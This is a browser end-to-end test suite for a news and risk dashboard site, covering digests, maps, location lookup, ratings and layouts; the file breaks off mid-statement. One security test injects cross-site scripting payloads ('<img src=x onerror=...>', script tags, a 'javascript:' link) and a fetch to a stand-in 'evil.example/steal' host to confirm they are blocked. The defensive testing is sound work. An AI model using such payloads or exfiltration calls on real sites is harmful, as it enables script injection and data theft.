// Uses the site the way a person would, in a real browser with fake feeds. Fails on any script error or broken promise.
// Run: npm run test:browser. Add SHOTS=folder to keep pictures.
import assert from "node:assert";
import fs from "node:fs";
import { open, done } from "./fake.mjs";

const shots = process.env.SHOTS;
const text = async (p, s) => (await p.innerText(s)).replace(/\s+/g, " ");
const has = (where, ...words) =>
  words.forEach(w =>
    assert.ok(w instanceof RegExp ? w.test(where) : where.includes(w), `expected ${w} in: ${where.slice(0, 2500)}`),
  );
const shot = async (p, name) => {
  if (shots) await p.screenshot({ path: `${shots}/${name}.png` });
};
const steps = [];
const pages = [];
const step = async (name, run) => {
  try {
    await run();
    steps.push("ok   " + name);
  } catch (e) {
    for (const c of pages) await c.evaluate(() => document.querySelector("#dlg")?.close()).catch(() => {});
    steps.push("FAIL " + name + "\n     " + e.message.split("\n").slice(0, 4).join("\n     "));
    process.exitCode = 1;
  }
};
const overflow = p => p.evaluate(() => document.documentElement.scrollWidth - innerWidth);

{
  // A computer
  const { b, p, errs } = await open({ wait: 9000 });
  pages.push(p);
  p.setDefaultTimeout(8000);
  await step("feeds, ratings and map load", async () => {
    has(await text(p, "#body"), "Right now", "Highest risk");
    assert.ok(await p.locator(".maplibregl-canvas").count());
    await shot(p, "overview");
  });
  await step("the menu starts with the digest's split D, then the overview", async () => {
    assert.deepEqual(
      (await p.locator("#nav button").allInnerTexts()).map(t => t.replace(/\s+/g, " ").trim()),
      ["Digest", "Overview", "Countries", "News", "Network 3 quiet spots", "Links", "Case file"],
    );
    const d = await p.locator("#nav .mark").boundingBox();
    assert.ok(d.width > 30 && d.height > 30);
    assert.equal(
      await p.evaluate(() => getComputedStyle(document.querySelector("#split-d .slip")).fill),
      "rgb(183, 155, 255)",
    );
    assert.equal(await text(p, "#worktitle"), "Overview");
    for (const c of ["lamp", "lamp part", "lamp bad", "lamp good"]) {
      const size = await p.evaluate(v => {
        const l = document.querySelector(".lamp");
        const was = l.className;
        l.className = v;
        const r = [l.offsetWidth, l.offsetHeight];
        l.className = was;
        return r;
      }, c);
      assert.ok(size[0] === size[1] && size[0] < 14, `${c} is a small round light, not ${size}`);
    }
  });
  await step("seas are named on the map, and can be switched off", async () => {
    const named = () =>
      p.evaluate(async () => {
        const { map } = await import("/ui/map.js");
        return [...new Set(map.queryRenderedFeatures({ layers: ["seas"] }).map(f => f.properties.name))];
      });
    has((await named()).join(), "Indian Ocean", "Arabian Sea");
    await shot(p, "seas");
    await p.click("#layersbtn");
    await p.locator("#layers label", { hasText: "Seas and lakes" }).click();
    await p.waitForTimeout(600);
    assert.deepEqual(await named(), []);
    await p.locator("#layers label", { hasText: "Seas and lakes" }).click();
    await p.click("#layers [data-do=layers]");
    await p.waitForTimeout(600);
    assert.ok((await named()).length > 3);
  });
  await step("the digest shows the day three ways, over the map", async () => {
    await p.click("#nav [data-section=digest]");
    await p.waitForTimeout(400);
    assert.match(p.url(), /#digest$/);
    assert.ok(!(await p.locator("#map").isVisible()));
    has(
      await text(p, "#body"),
      "Most covered",
      "Truck crash kills at least 41 in Nigeria",
      "3 newsrooms",
      "Deadly, but barely covered",
      /45 At least 45 people are killed when a ferry capsizes/,
      /Yemen, up \d+ to \d+\. Attack by Saudi Arabia in Mocha/,
      "Lifted: New Jersey",
    );
    await shot(p, "digest");
    await p.click("#body [data-val=places]");
    assert.match(p.url(), /#digest:places$/);
    const t = await text(p, "#body");
    has(
      t,
      "The internet, worldwide",
      "Three places have gone quiet online",
      /Cloudflare locations 11 of 13 online, 1 lost today/,
      "1 of 10 report problems",
      /Africa .*Truck crash.* 1 of 2 Cloudflare locations online/,
      /Middle East .*10 of 11 cloud regions answering \(1 long-running outage\)/,
      "UK Foreign Office on Cuba: Avoid all travel.",
    );
    assert.ok(!/undefined|NaN|\[object/.test(t), "no missing values");
    const reach = state =>
      p.evaluate(async v => {
        const { HEALTH } = await import("/core/state.js");
        const { paint } = await import("/ui/paint.js");
        HEALTH.ioda.state = v;
        paint();
      }, state);
    await reach("bad");
    const blind = await text(p, "#body");
    await reach("good");
    has(blind, "The outage detector can’t be reached right now");
    assert.ok(!blind.includes("Nowhere has gone quiet"), "silence isn't reported as calm when nothing can be measured");
    await p.locator("[data-do=jump]", { hasText: "Oceania" }).click();
    await p.evaluate(async () => (await import("/ui/paint.js")).paint()); // as when a feed arrives at that moment
    assert.ok((await p.locator("#body").evaluate(e => e.scrollTop)) > 500, "a jump lands even if a feed arrives");
    await p.locator(".digest .nums .dl", { hasText: "Ukraine" }).click();
    await p.waitForTimeout(500);
    has(await text(p, "#insp"), "Ukraine", "Why this rating");
    assert.ok(await p.locator(".digest").isVisible(), "details open beside it");
    await shot(p, "digest-open");
    await p.click("#insp [data-do=close]");
    assert.match(p.url(), /#digest:places$/, "closing details brings its address back");
    await p.click("#body [data-val=changes]");
    await p.evaluate(() => {
      location.hash = "digest";
    });
    await p.waitForTimeout(300);
    has(await text(p, "#body"), "Most covered"); // the plain link means the first tab, not the last one used
    await p.click("#body [data-val=changes]");
    has(
      await text(p, "#body"),
      "Why they moved",
      /Venezuela, up \d+ Venezuela went quiet online/,
      "State of emergency in New Jersey",
    );
    await shot(p, "digest-changes");
    await p.keyboard.press("l");
    assert.ok(await p.locator("#layers").isVisible(), "map layers bring the map back");
    assert.ok(!p.url().includes("#digest"));
    await p.keyboard.press("l");
  });
  await step("near you asks for a place, then shows the next two days and every check", async () => {
    await p.evaluate(() => {
      location.hash = "digest:near";
    });
    await p.waitForTimeout(400);
    has(await text(p, "#body"), "What’s near you?", "Use my location", "rounded to about a mile");
    await shot(p, "near-ask");
    await p.fill("#place", "seat");
    has(await text(p, ".towns"), "Seattle");
    assert.equal(await p.evaluate(() => document.activeElement.id), "place", "typing isn't interrupted");
    await p.press("#place", "Enter");
    await p.waitForFunction(() => document.querySelector(".terms"), null, { timeout: 15000 });
    const t = await text(p, "#body");
    has(
      t,
      "Near Seattle",
      /One minor warning covers you: coastal flood advisory, until/,
      "Coastal Flood Advisory",
      "Where you are",
      /Flood Watch.*Mason/,
      /Wind Advisory.*Foothills of Central King County and 2 more areas/,
      /Rain 90%/,
      "2 this week, the strongest magnitude 1.7",
      /\d miles south/,
      "Columbia",
      "Not tracked",
      "Could reach you",
      "Local news",
    );
    for (const no of ["Blizzard", "Frost Advisory", "undefined", "NaN", "[object"])
      assert.ok(!t.includes(no), no + " shouldn't be on the page");
    assert.match(p.url(), /#digest:near$/, "the address doesn't say where");
    assert.ok(!(await p.locator("#body [data-do=share]").count()), "there's no link to copy");
    assert.equal(await p.evaluate(async () => (await import("/core/state.js")).S.place.name), "Seattle");
    await shot(p, "near");
    await p.locator(".checks .dl").first().click();
    await p.waitForTimeout(400);
    assert.ok(await p.locator("#insp").isVisible(), "a check opens its details");
    await p.click("#insp [data-do=close]");
    await p.click("[data-do=placing]");
    await p.click("[data-do=unplace]");
    has(await text(p, "#body"), "Use my location");
    assert.equal(await p.evaluate(() => JSON.parse(localStorage.getItem("deadair")).place), null, "and it's forgotten");
    await p.evaluate(() => {
      navigator.geolocation.getCurrentPosition = (ok, no) => no({ code: 1 });
    });
    await p.click("[data-do=locate]");
    await p.waitForTimeout(200);
    has(await text(p, "#body"), "Your browser didn't share your location");
    await p.evaluate(() => {
      navigator.geolocation.getCurrentPosition = ok => ok({ coords: { latitude: 52.52437, longitude: 13.41053 } });
    });
    await p.click("[data-do=locate]");
    await p.waitForFunction(() => document.querySelector(".checks"), null, { timeout: 15000 });
    has(
      await text(p, "#body"),
      "Near Berlin",
      "Heavy rain",
      "°C",
      "Not tracked here",
      "Norwegian Meteorological Institute",
    );
    assert.deepEqual(
      await p.evaluate(async () => (({ lat, lon, cc }) => [lat, lon, cc])((await import("/core/state.js")).S.place)),
      [52.52, 13.41, "DE"],
      "a location is rounded before it's kept",
    );
    await shot(p, "near-berlin");
    await p.click("[data-do=placing]");
    await p.click("[data-do=unplace]");
    await p.click("#nav [data-section=overview]");
  });
  await step("breaking stories are grouped, with one-source ones marked", async () => {
    has(await text(p, "#body"), "Breaking");
    await p.click("#nav [data-section=feed]");
    await p.waitForTimeout(300);
    const t = await text(p, "#body");
    has(t, "Truck crash kills at least 41 in Nigeria", "3 newsrooms", /Only (Reuters|CNN|Al Jazeera) so far/);
    await p.click("#body [data-val=trending]");
    const people = await text(p, "#body");
    has(
      people,
      "News people are sharing",
      "shared by 160 people",
      "Trending on Bluesky",
      "Storm hits the West",
      "of floods</b>",
      "Pentagon Pizza Index",
    );
    await shot(p, "trending");
    await p.click("#body [data-val=breaking]");
    for (const no of ["holiday cookie", "bad link", "years ago", "A film everyone hates"])
      assert.ok(!(t + people).includes(no), no + " should be left out");
    await shot(p, "breaking");
    await p.locator(".story", { hasText: "41 in Nigeria" }).click();
    await p.waitForTimeout(500);
    has(
      await text(p, "#insp"),
      "3 newsrooms",
      "truck collision in Nigeria",
      "isn't a count of independent confirmations",
    );
    await shot(p, "story");
  });
  await step("status pages are compared with our own checks", async () => {
    await p.click("#nav [data-section=network]");
    await p.click("#body [data-val=services]");
    assert.equal(await p.getAttribute("#body [data-val=services]", "aria-pressed"), "true", "the chosen tab is marked");
    const t = await text(p, "#body");
    has(
      t,
      "Status pages that don't match",
      "1 long-running mismatch",
      "SMS delays to some networks",
      "can't be read from a web page",
      "They list open problems in 1 region",
    );
    await shot(p, "status");
    await p.evaluate(() => {
      document.querySelectorAll("details.plain").forEach(d => {
        d.open = true;
      });
    });
    await p.locator(".clash", { hasText: "UAE" }).click();
    has(await text(p, "#insp"), "What AWS says", "still lists a disruption here", "Increased Error Rates");
  });
  await step("search opens a country with its details", async () => {
    await p.fill("#q", "cuba");
    await p.waitForTimeout(200);
    await p.keyboard.press("Enter");
    await p.waitForTimeout(800);
    has(
      await text(p, "#insp"),
      "Cuba",
      "Why this rating",
      "Avoid all travel",
      "US State Department",
      "Level 3: reconsider travel",
      "Global Affairs Canada",
      "may be out of date and isn't counted",
    );
  });
  await step("a map marker shows its events, with severity apart from support", async () => {
    await p.evaluate(async () => {
      const { D } = await import("/core/state.js");
      location.hash = encodeURIComponent("event:" + D.events.find(e => /Havana/.test(e.place)).id);
    });
    await p.waitForTimeout(600);
    has(await text(p, "#insp"), "Attack by the United States in Havana", "Severity comes from the type of event");
    await shot(p, "event");
    await p.evaluate(() => {
      location.hash = "country:CU";
    });
    await p.waitForTimeout(500);
  });
  await step("states of emergency are listed, mapped and explained by state", async () => {
    await p.click("#nav [data-section=overview]");
    if (!(await p.locator("#body .soe").count())) await p.click("#nav [data-section=overview]");
    const t = await text(p, "#body");
    has(
      t,
      "States of emergency",
      "State of emergency in Wyoming: cyberattacks",
      "in force until March 31",
      "All 3 emergencies",
    );
    assert.ok(!t.includes("Ohio"), "one unknown site isn't enough");
    await shot(p, "emergencies-overview");
    await p.locator('[data-open="soe:all"]').first().click();
    await p.waitForTimeout(400);
    has(
      await text(p, "#insp"),
      "3 in force in the US and Canada",
      "US states",
      "Canadian provinces and territories",
      "Nunavut: power outages",
      "Lifted in the past three days",
      "New Jersey",
    );
    await shot(p, "emergencies");
    await p.locator("#insp .soe", { hasText: "Wyoming" }).click();
    await p.waitForTimeout(400);
    has(await text(p, "#insp"), "No report that it has ended", "governor.wyo.gov, ", "In the news");
    await p.evaluate(async () => {
      const { loadRegional } = await import("/feeds/local.js");
      await loadRegional();
      const { areaNamed } = await import("/core/areas.js");
      location.hash = "region:" + areaNamed("US", "Wyoming").id;
    });
    await p.waitForTimeout(1500);
    has(
      await text(p, "#insp"),
      "Wyoming",
      "State of emergency",
      "Federal declarations",
      "Major disaster: Severe storms",
      "for 3 counties or areas",
      /Risk 1[5-9] of 100/,
    );
    await shot(p, "emergency-state");
    await p.evaluate(async () => {
      const { D } = await import("/core/state.js");
      window.__n = D.events
        .filter(e => e.src === "Environment Canada" || e.src === "Emergency Info BC")
        .map(e => e.title)
        .join("|");
    });
    assert.equal(await p.evaluate(() => window.__n), "Wreckhouse wind warning|Evacuation order: Kilgard Road");
    await p.evaluate(() => {
      location.hash = "country:CU";
    });
    await p.waitForTimeout(500);
  });
  await step("the About page says how each feed is kept up to date", async () => {
    await p.click("#about");
    has(
      await text(p, "#dlg"),
      "Fetched by your browser",
      /Every minute USGS earthquakes/,
      /Every 10 minutes [^.]*Betting odds/,
      "Prepared by GitHub",
      "From Radio Za-Za",
      "Every six hours",
      /was published \w+ \d+ \w+/,
    );
    await shot(p, "about");
    await p.click("#dlg [data-do=shut]");
  });
  await step("a saved item keeps its note", async () => {
    await p.click("#insp [data-do=save]");
    await p.click("#nav [data-section=cases]");
    await p.fill("[data-note]", "Check port status");
    await p.waitForTimeout(400);
    assert.equal(await p.inputValue("[data-note]"), "Check port status");
  });
  await step("links open the reports behind them", async () => {
    await p.click("#nav [data-section=links]");
    await p.locator(".lrow").first().click();
    has(await text(p, "#insp"), "Reports behind this");
  });
  await step("the time strip looks back", async () => {
    await p.locator("#scrub").evaluate(e => {
      e.value = 60;
      e.dispatchEvent(new Event("input", { bubbles: true }));
    });
    await p.waitForTimeout(300);
    has(await text(p, "#past"), "Showing");
    await p.click("[data-do=live]");
  });
  await step("countries break down by region", async () => {
    await p.click("#nav [data-section=countries]");
    await p.click("#body [data-val=risk]");
    await p.click("#by [data-val=true]");
    await p.waitForTimeout(2500);
    has(await text(p, "#body"), "Sinaloa");
    has(await text(p, "#legend"), "Nothing recorded");
    await shot(p, "regions");
  });
  await step("every region can be opened from the map, even with nothing recorded", async () => {
    for (const [cc, land] of [
      ["KZ", "Kazakhstan"],
      ["US", "United States"],
      ["AU", "Australia"],
    ]) {
      await p.evaluate(c => {
        location.hash = "country:" + c;
      }, cc);
      await p.waitForTimeout(1600);
      const m = await p.locator("#map").boundingBox();
      await p.mouse.click(m.x + m.width / 2 + 70, m.y + m.height / 2 - 60);
      await p.waitForTimeout(500);
      const id = decodeURIComponent(p.url()).split("#")[1] || "";
      assert.match(id, /^region:/, `${land}: opened ${id}`);
      has(await text(p, "#insp"), land);
      if (cc === "US") await shot(p, "state");
    }
    await p.evaluate(() => {
      location.hash = "country:US";
    });
    await p.waitForTimeout(500);
    await p.locator("#insp summary", { hasText: "All 51 regions" }).click();
    await p.locator("#insp .names button", { hasText: "Vermont" }).click();
    has(await text(p, "#insp"), "Vermont", "United States");
    await p.click("#layersbtn");
    await p.locator("label", { has: p.locator("input[name=shade][value=home]") }).click();
    await p.click("#layers [data-do=layers]");
    await p.waitForTimeout(400);
    assert.equal(
      await p.getAttribute("#by [data-val=true]", "aria-pressed"),
      "true",
      "regions stay on for national shadings",
    );
    await p.click("#layersbtn");
    await p.locator("label", { has: p.locator("input[name=shade][value=risk]") }).click();
    await p.click("#layers [data-do=layers]");
    await p.click("#nav [data-section=countries]");
    if (!(await p.locator("#body .risk").count())) await p.click("#nav [data-section=countries]");
    await p.waitForTimeout(300);
  });
  await step("a region shows deaths, live internet and its own travel advice", async () => {
    await p.locator(".risk", { hasText: "Sinaloa" }).click();
    await p.waitForTimeout(2500);
    const t = await text(p, "#insp");
    has(
      t,
      "Sinaloa",
      "1,480 deaths",
      "January to November 2026",
      "Networks answering",
      /5\d% of its usual high/,
      "67% of its internet routes disappeared",
      "Los Mochis",
      "Across Mexico",
    );
    assert.ok(!t.includes("Tijuana"), "advice for another state isn't shown");
    await shot(p, "region");
  });
  await step("too few networks to measure isn't shown as an outage", async () => {
    await p.evaluate(() => {
      location.hash = "region:MEX-2706";
    });
    await p.waitForTimeout(2000);
    has(await text(p, "#insp"), "Baja California", "Internet routes: too few here to measure", "Tijuana");
    await p.evaluate(() => {
      location.hash = "region:MEX-2711";
    });
    await p.waitForTimeout(800);
  });
  await step("shading by internet and by deaths also splits", async () => {
    await p.click("#layersbtn");
    for (const [v, w] of [
      ["net", "Internet drop"],
      ["wars", "Deaths in a year"],
    ]) {
      await p.locator("label", { has: p.locator(`input[name=shade][value=${v}]`) }).click();
      await p.waitForTimeout(400);
      has(await text(p, "#legend"), w);
    }
    await p.locator("label", { has: p.locator("input[name=shade][value=risk]") }).click();
    await p.click("#layers [data-do=layers]");
  });
  await step("regions can be found by name and linked to", async () => {
    await p.fill("#q", "sinal");
    await p.waitForTimeout(300);
    has(await text(p, "#hits"), "Sinaloa, Mexico");
    await p.keyboard.press("Escape");
    has(decodeURIComponent(p.url()), "region:MEX-2711");
  });
  await step("the Project 2025 page adds up", async () => {
    await p.click("#nav [data-section=overview]");
    has(await text(p, "#body"), "13 of 40 goals carried out, 13 under way");
    await p.locator('[data-open="plan:p2025"]').first().click();
    await p.waitForTimeout(400);
    const t = await text(p, "#insp");
    has(
      t,
      "49% by the tracker's own measure",
      "14 not started",
      "What counts towards the US rating",
      "These goals fit the five warning signs",
      "On their own they add",
    );
    await p.locator('[data-part="second"] summary').click();
    has(await text(p, "#insp"), "28 of 58 proposals", "comes to 30");
    await p.locator('[data-part="goals"] summary').click();
    await p.waitForTimeout(300);
    has(await text(p, "#insp"), "Goal with <img");
    await shot(p, "plan");
  });
  await step("how a rating adds up is explained, for countries and regions", async () => {
    await p.evaluate(() => {
      location.hash = "country:CU";
    });
    await p.waitForTimeout(600);
    await p.locator("#insp [data-do=how]").click();
    await p.waitForTimeout(300);
    const sums = () =>
      p.evaluate(() => {
        const n = e => +e.textContent.replace("+", "");
        const l = [...document.querySelectorAll("#howeg ol>li")];
        const b = l.map(x => n(x.querySelector(":scope>b")));
        return { parts: b.slice(0, -1).reduce((a, x) => a + x, 0), total: b.at(-1), name: l.at(-1).innerText };
      });
    let s = await sums();
    has(s.name, "Cuba");
    assert.ok(s.total > 0);
    assert.equal(Math.min(100, s.parts), s.total);
    await shot(p, "how");
    await p.locator("#dlg details summary", { hasText: "Conflict" }).first().click();
    has(
      await text(p, "#dlg"),
      "Attack by another country 20",
      "Plus, for 100 deaths +13.3",
      "How bad, and how sure",
      "fifty stories about one attack count as one attack",
    );
    await p.locator("#dlg details").first().scrollIntoViewIfNeeded();
    await shot(p, "how-rules");
    await p.selectOption("[data-local=how]", "region:MEX-2711");
    s = await sums();
    has(s.name, "Sinaloa");
    assert.equal(Math.min(100, s.parts), s.total);
    has(await text(p, "#howeg"), "1,480 deaths");
    assert.ok(await p.locator("#dlg details[open]").count(), "changing the example leaves the rules open");
    await p.click("#dlg [data-do=shut]");
    await p.evaluate(() => {
      location.hash = "how";
    });
    await p.waitForTimeout(900);
    has(await text(p, "#dlg"), "How ratings work", "Countries compared with regions");
    await p.click("#dlg [data-do=shut]");
  });
  await step("feeds rest in a background tab unless alerts need them", async () => {
    const runs = await p.evaluate(async () => {
      const { feed, S, HEALTH } = await import("/core/state.js");
      const hide = v => {
        Object.defineProperty(document, "hidden", { value: v, configurable: true });
        document.dispatchEvent(new Event("visibilitychange"));
      };
      const tick = () => new Promise(f => setTimeout(f, 60));
      const n = { needed: 0, other: 0 };
      const was = S.alerts;
      S.alerts = false;
      hide(true);
      feed("t1", "Test 1", 999, async () => n.needed++);
      feed("t2", "Test 2", 999, async () => n.other++, false);
      await tick();
      const hidden = { ...n };
      hide(false);
      await tick();
      const back = { ...n };
      S.alerts = true;
      hide(true);
      feed("t3", "Test 3", 999, async () => n.needed++);
      feed("t4", "Test 4", 999, async () => n.other++, false);
      await tick();
      const alerting = { ...n };
      S.alerts = was;
      hide(false);
      delete document.hidden;
      await tick();
      for (const k of ["t1", "t2", "t3", "t4"]) delete HEALTH[k];
      return [hidden, back, alerting];
    });
    assert.deepEqual(runs, [
      { needed: 0, other: 0 },
      { needed: 1, other: 1 },
      { needed: 2, other: 1 },
    ]);
  });
  await step("hostile text and scripts are stopped", async () => {
    await p.evaluate(async () => {
      const { D } = await import("/core/state.js");
      const { paint } = await import("/ui/paint.js");
      const bad = "<img src=x onerror=window.__w=1>\"'><script>window.__w=1</script>";
      const was = { ...D };
      D.stories = [
        {
          ...D.stories[0],
          id: bad,
          title: bad,
          outlets: [bad, "B"],
          items: [{ text: bad + bad + bad, outlet: bad, time: Date.now() }],
        },
      ];
      D.quiet = [{ ...D.quiet[0], id: bad, name: bad }];
      D.markets = [{ ...D.markets[0], title: bad, day: 0.4 }];
      D.services = [{ name: bad, level: "major", words: bad, url: "javascript:alert(1)" }];
      D.ratings = D.ratings.map(r => ({
        ...r,
        name: bad,
        change: 9,
        moves: [{ part: "conflict", by: 9, items: [{ why: bad, by: 9, fresh: true }] }],
      }));
      for (const tab of ["", ":places", ":changes"]) {
        location.hash = "digest" + tab;
        await new Promise(f => setTimeout(f, 200));
        paint();
        window.__seen = (window.__seen || 0) + document.querySelector("#body").innerText.includes("<img src=x onerror");
      }
      Object.assign(D, was);
      location.hash = "s:overview";
      paint();
    });
    assert.equal(await p.evaluate(() => window.__seen), 3, "hostile text is shown as plain words in every digest tab");
    assert.equal(
      await p.evaluate(() => {
        try {
          document.body.insertAdjacentHTML("beforeend", "<img src=x onerror=window.__w=1>");
        } catch {
          /* blocked outright */
        }
        return document.querySelectorAll("img[src=x]").length;
      }),
      0,
    );
    assert.equal(
      await p.evaluate(() =>
        fetch("https://evil.example/steal").then(
          () => "sent",
          () => "blocked",
        ),
      ),
      "blocked",
    );
    assert.equal(await p.evaluate(() => window.__w), undefined);
  });
  await step("no script errors", async () =>
    assert.deepEqual(
      errs.filter(e => !/evil|Content Security|TrustedScript|Trusted/.test(e)),
      [],
    ),
  );
  assert.equal(await overflow(p), 0);
  await b.close();
}
{
  // A browser that can't draw the map
  const { b, p, errs } = await open({ wait: 7000, flat: true });
  await step("everything but the map works without 3D graphics", async () => {
    has(await text(p, "#map"), "can't draw the map");
    await p.click("#nav [data-section=feed]");
    has(await text(p, "#body"), "Truck crash kills at least 41");
    await p.locator(".story").first().click();
    await p.waitForTimeout(300);
    has(await text(p, "#insp"), "newsroom");
    await p.click("#nav [data-section=countries]");
    await p.click("#body [data-val=risk]");
    await p.click("#by [data-val=true]");
    await p.waitForTimeout(2000);
    await p.locator(".risk").first().click();
    await p.click("#layersbtn");
    await p.click('#layers [data-val="Disasters"]');
    assert.deepEqual(
      errs.filter(e => !/webgl/i.test(e)),
      [],
    );
  });
  await b.close();
}
{
  // Accessibility, checked by axe on every kind of page
  const axe = fs.readFileSync(new URL(import.meta.resolve("axe-core/axe.min.js")), "utf8");
  for (const size of [
    { width: 1440, height: 900 },
    { width: 390, height: 844 },
  ]) {
    const { b, p } = await open({ size, wait: 7000, touch: size.width < 900 });
    const dev = await p.context().newCDPSession(p);
    await dev.send("Runtime.evaluate", { expression: axe }); // past the page's own rules, which refuse outside scripts
    await step(`no accessibility faults at ${size.width} wide`, async () => {
      const views =
        "s:overview s:countries s:feed s:network s:links s:cases country:CU country:US soe:all how digest digest:places digest:changes digest:near".split(
          " ",
        );
      for (const view of views) {
        await p.evaluate(v => {
          document.querySelector("#dlg").close();
          location.hash = v;
        }, view);
        await p.waitForTimeout(700);
        const faults = await p.evaluate(async () =>
          (await window.axe.run(document, { resultTypes: ["violations"] })).violations.map(
            v => `${v.impact}: ${v.help} (${v.nodes[0].target})`,
          ),
        );
        assert.deepEqual(faults, [], view);
      }
    });
    await b.close();
  }
}
for (const [w, h] of [
  [1440, 860],
  [390, 844],
]) {
  // The opening screen
  const { b, p, errs } = await open({ splash: true, wait: 1, size: { width: w, height: h }, touch: w < 901 });
  const gone = () => p.waitForFunction(() => document.querySelector("#splash").hidden, null, { timeout: 12000 });
  await step(`the opening tunes in to the feeds, then lands in the header at ${w} wide`, async () => {
    await p.waitForFunction(() => document.querySelectorAll("#splash .dial .good").length > 4, null, { timeout: 9000 });
    has(await text(p, "#splash"), /\d+ of \d\d feeds/, "Skip");
    assert.ok(
      await p.evaluate(() => document.querySelector("#body").closest("[inert]") !== null),
      "the page behind can't be reached yet",
    );
    await shot(p, "splash-" + w);
    await gone();
    assert.equal(await p.locator("[inert]").count(), 0);
    assert.ok(await p.locator(w > 900 ? ".wordmark" : ".mini").isVisible());
    assert.equal(await overflow(p), 0);
    await p.reload();
    await p.waitForTimeout(400);
    assert.ok(!(await p.locator("#splash").isVisible()), "it shows once per visit");
    assert.deepEqual(errs, []);
  });
  if (w > 900)
    await step("the opening can be skipped, replayed, and never blocks a link", async () => {
      await p.waitForTimeout(3000);
      await p.click("#about");
      await p.click("#dlg [data-do=intro]");
      assert.ok(await p.locator("#splash").isVisible());
      await p.keyboard.press("Escape");
      await p.waitForTimeout(900);
      assert.ok(!(await p.locator("#splash").isVisible()));
      assert.equal(await p.locator("[inert]").count(), 0);
      await p.evaluate(() => {
        sessionStorage.clear();
        location.hash = "country:CU";
        location.reload();
      });
      await p.waitForTimeout(1500);
      assert.ok(!(await p.locator("#splash").isVisible()));
      const first = await p.evaluate(async () => {
        const { HEALTH } = await import("/core/state.js");
        const { paint } = await import("/ui/paint.js");
        const { section } = await import("/ui/actions.js");
        const { D } = await import("/core/state.js");
        const was = [{ ...HEALTH }, D.ratings, D.stories];
        for (const k in HEALTH) delete HEALTH[k];
        D.ratings = [];
        D.stories = [];
        section("digest");
        const said = document.querySelector("#body").innerText;
        Object.assign(HEALTH, was[0]);
        [D.ratings, D.stories] = was.slice(1);
        paint();
        return said;
      });
      has(first, "Reading the feeds.");
      assert.ok(
        !/can't be reached|0 of 0/.test(first),
        "the digest doesn't report a failure before it has asked anyone",
      );
      assert.deepEqual(errs, []);
    });
  await b.close();
}
for (const [w, h] of [
  [390, 844],
  [320, 640],
  [844, 390],
  [768, 1024],
  [901, 700],
  [1180, 760],
]) {
  // Phones, tablets and narrow windows
  const { b, p, errs } = await open({
    wait: 5000,
    size: { width: w, height: h },
    touch: w < 901,
    dpr: w < 500 ? 2 : 1,
  });
  await step(`fits ${w} by ${h}`, async () => {
    await p.locator(".risk").first().click();
    await p.waitForTimeout(700);
    assert.equal(await overflow(p), 0);
    assert.deepEqual(errs, []);
    const names = await p.evaluate(() =>
      [...document.querySelectorAll("#nav button:not(.desk) span:not(.sr)")].map(s => {
        const [a, b] = [s.getBoundingClientRect(), s.parentElement.getBoundingClientRect()];
        return a.height < 24 && a.left >= b.left - 1 && a.right <= b.right + 1 ? "" : s.textContent;
      }),
    );
    assert.equal(names.join(""), "", "menu names fit on one line");
    if (w < 901) {
      const edge = await p.evaluate(() => {
        const box = s => document.querySelector(s).getBoundingClientRect();
        const nav = box("#nav");
        const b = [...document.querySelectorAll("#nav button")]
          .map(x => x.getBoundingClientRect())
          .filter(x => x.width);
        const mark = document.querySelector("#nav [aria-current]").getBoundingClientRect();
        document.querySelector("#insp [data-do=close]").click();
        return {
          widths: Math.max(...b.map(x => x.width)) - Math.min(...b.map(x => x.width)),
          above: mark.top - nav.top,
          below: nav.bottom - mark.bottom,
          logo: box(".mini path").left,
          title: box("#worktitle").left,
          arrow: innerWidth - box("#fold path").right,
          list: innerWidth - box("#body .story").right,
        };
      });
      assert.ok(edge.widths < 1, "menu buttons are the same width");
      assert.ok(
        Math.abs(edge.above - edge.below) <= 1.5,
        `the highlight is centred: ${edge.above} above, ${edge.below} below`,
      );
      assert.ok(
        Math.abs(edge.logo - edge.title) < 3,
        `the logo starts where the text does: ${edge.logo}, ${edge.title}`,
      );
      assert.ok(
        Math.abs(edge.arrow - edge.list) < 3,
        `the arrow ends where the text does: ${edge.arrow}, ${edge.list}`,
      );
      await p.locator(".risk").first().click();
      await p.waitForTimeout(300);
    }
    if (w === 390) {
      await p.evaluate(() => {
        location.hash = "region:MEX-2711";
      });
      await p.waitForTimeout(3000);
      has(await text(p, "#insp"), "Sinaloa", "1,480 deaths");
      assert.equal(await overflow(p), 0);
      await shot(p, "phone-region");
    }
    await p.evaluate(() => {
      location.hash = "how:country:CU";
    });
    await p.waitForTimeout(700);
    has(await text(p, "#howeg"), "Cuba");
    if (w === 390) {
      const was = await text(p, "#howeg .sum>b");
      await p.evaluate(async () => {
        const { D, emit } = await import("/core/state.js");
        D.reports.wiki = [
          ...D.reports.wiki,
          {
            text: "Twenty people are killed in an airstrike in Havana, Cuba",
            kind: "conflict",
            time: Date.now() - 6e4,
            deaths: 20,
            outlet: "X",
            url: "https://x.example/new",
            place: { name: "Havana, Cuba", cc: "CU", lon: -82.4, lat: 23.1 },
          },
        ];
        emit("data");
      });
      await p
        .waitForFunction(old => document.querySelector("#howeg .sum>b").innerText !== old, was, { timeout: 12000 })
        .catch(() => assert.fail("the example doesn't follow new data"));
    }
    assert.ok(
      await p.evaluate(() => {
        const d = document.querySelector("#dlg");
        return d.scrollWidth <= d.clientWidth;
      }),
      "the explainer fits",
    );
    if (w < 400) await shot(p, "how-" + w);
    await p.evaluate(async () => {
      const { S } = await import("/core/state.js");
      S.place = { lat: 47.61, lon: -122.33, cc: "US", name: "Seattle" };
    });
    for (const tab of ["near", "top", "places", "changes"]) {
      await p.evaluate(t => {
        document.querySelector("#dlg").close();
        document.querySelector("#insp [data-do=close]")?.click();
        location.hash = "digest:" + t;
      }, tab);
      await p.waitForTimeout(400);
      assert.ok(await p.locator(".digest").isVisible(), tab + " shows");
      assert.equal(await p.evaluate(() => document.querySelector("#body").scrollTop), 0, tab + " starts at the top");
      assert.ok(
        await p.evaluate(
          () => document.querySelector("#body").scrollWidth <= document.querySelector("#body").clientWidth,
        ),
        tab + " fits",
      );
      if (w < 400) await shot(p, `digest-${tab}-${w}`);
    }
  });
  await b.close();
}
for (const relay of ["up", "down"]) {
  const { b, p, errs } = await open({ relay, wait: 9000 });
  await step(`the site with its relay ${relay}`, async () => {
    const got = await p.evaluate(async () => {
      const { D, HEALTH } = await import("/core/state.js");
      const { covered } = await import("/intel/near.js");
      return {
        relay: HEALTH.relay.state,
        others: Object.entries(HEALTH).filter(([k, h]) => k !== "relay" && h.state === "good").length,
        events: D.events.length,
        french: D.events.find(e => e.src === "MeteoAlarm")?.title,
